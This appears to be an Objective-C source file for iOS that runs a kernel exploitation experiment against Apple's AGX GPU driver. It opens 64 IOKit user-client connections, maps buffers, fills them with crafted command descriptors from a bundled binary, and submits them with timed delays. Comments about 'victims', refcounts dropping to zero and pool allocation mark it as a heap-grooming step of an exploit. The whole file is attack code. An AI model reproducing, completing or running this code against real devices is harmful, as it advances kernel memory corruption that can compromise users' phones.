#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <time.h>
#include <sys/time.h>
#include <mach/mach.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[1024]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowSec(void) {
    struct timeval tv; gettimeofday(&tv, NULL);
    return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static void runExperiment() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"pool_o1.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    logline("POOL_O1 begin wall=%.6f compA_len=%lu\n", nowSec(), (unsigned long)dA.length);

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    static io_connect_t conns[66];
    static uint64_t qids[66];
    static uint32_t ridsA[66], ridsB[66];
    static uint64_t vasA[66], vasB[66];

    for (int i = 0; i < 64; i++) {
        double t0 = nowSec();
        io_connect_t c = 0;
        kern_return_t krOpen = IOServiceOpen(svc, mach_task_self(), 1, &c);
        conns[i] = c;
        if (krOpen != KERN_SUCCESS) { logline("idx %d OPEN FAIL kr=%#x\n", i, krOpen); break; }
        uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
        kern_return_t kr6 = IOConnectCallMethod(c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
        uint64_t qid = *(uint64_t*)qOut; qids[i] = qid;
        uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
        IOConnectCallMethod(c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
        uint64_t nqId = *(uint32_t*)(nOut + 8);
        uint64_t bIn[2] = {qid, nqId};
        IOConnectCallMethod(c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
        uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
        IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
        IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
        vasA[i] = *(uint64_t*)oA; ridsA[i] = *(uint32_t*)(oA + 12);
        vasB[i] = *(uint64_t*)oB; ridsB[i] = *(uint32_t*)(oB + 12);

        memset((void*)vasA[i], 0, 0x4000);
        memset((void*)vasB[i], 0, 0x1000);
        memcpy((void*)vasA[i], pA, 0x404); // exact [0xac..0x404) + prefix zeros
        uint8_t* b = (uint8_t*)vasB[i];
        *(uint32_t*)(b + 8) = 1; *(uint32_t*)(b + 12) = 0x80000000;
        *(uint32_t*)(b + 0x18) = 0xac; *(uint32_t*)(b + 0x1c) = 0x404;
        uint8_t rec[0x40] = {0};
        *(uint32_t*)rec = ridsA[i]; *(uint32_t*)(rec + 4) = ridsB[i];
        uint64_t si[4] = {qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;

        double ts = nowSec();
        kern_return_t ks = IOConnectCallMethod(c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
        double te = nowSec();
        logline("SUB idx=%d wall_t0=%.6f t_submit=%.6f t_end=%.6f open_kr=%#x kr6=%#x ks=%#x status=%llu\n",
                i, t0, ts, te, krOpen, kr6, ks, (unsigned long long)so[0]);
        // Serialize: let restart/abort settle so descriptor cleanup drops refcount to 0 before next pool_alloc.
        usleep(i == 63 ? 800 * 1000 : 70 * 1000);
    }
    logline("POOL_O1 all_submitted wall=%.6f holding all conns open 3s\n", nowSec());
    usleep(3 * 1000 * 1000);
    logline("POOL_O1 done (exiting without closing/reusing victims)\n");
    fclose(lf);
    exit(0);
}

int main() {
    @autoreleasepool {
        // Detach immediately so main() returns before UIKit 20s process-launch watchdog.
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            runExperiment();
        });
        CFRunLoopRun();
        return 0;
    }
}
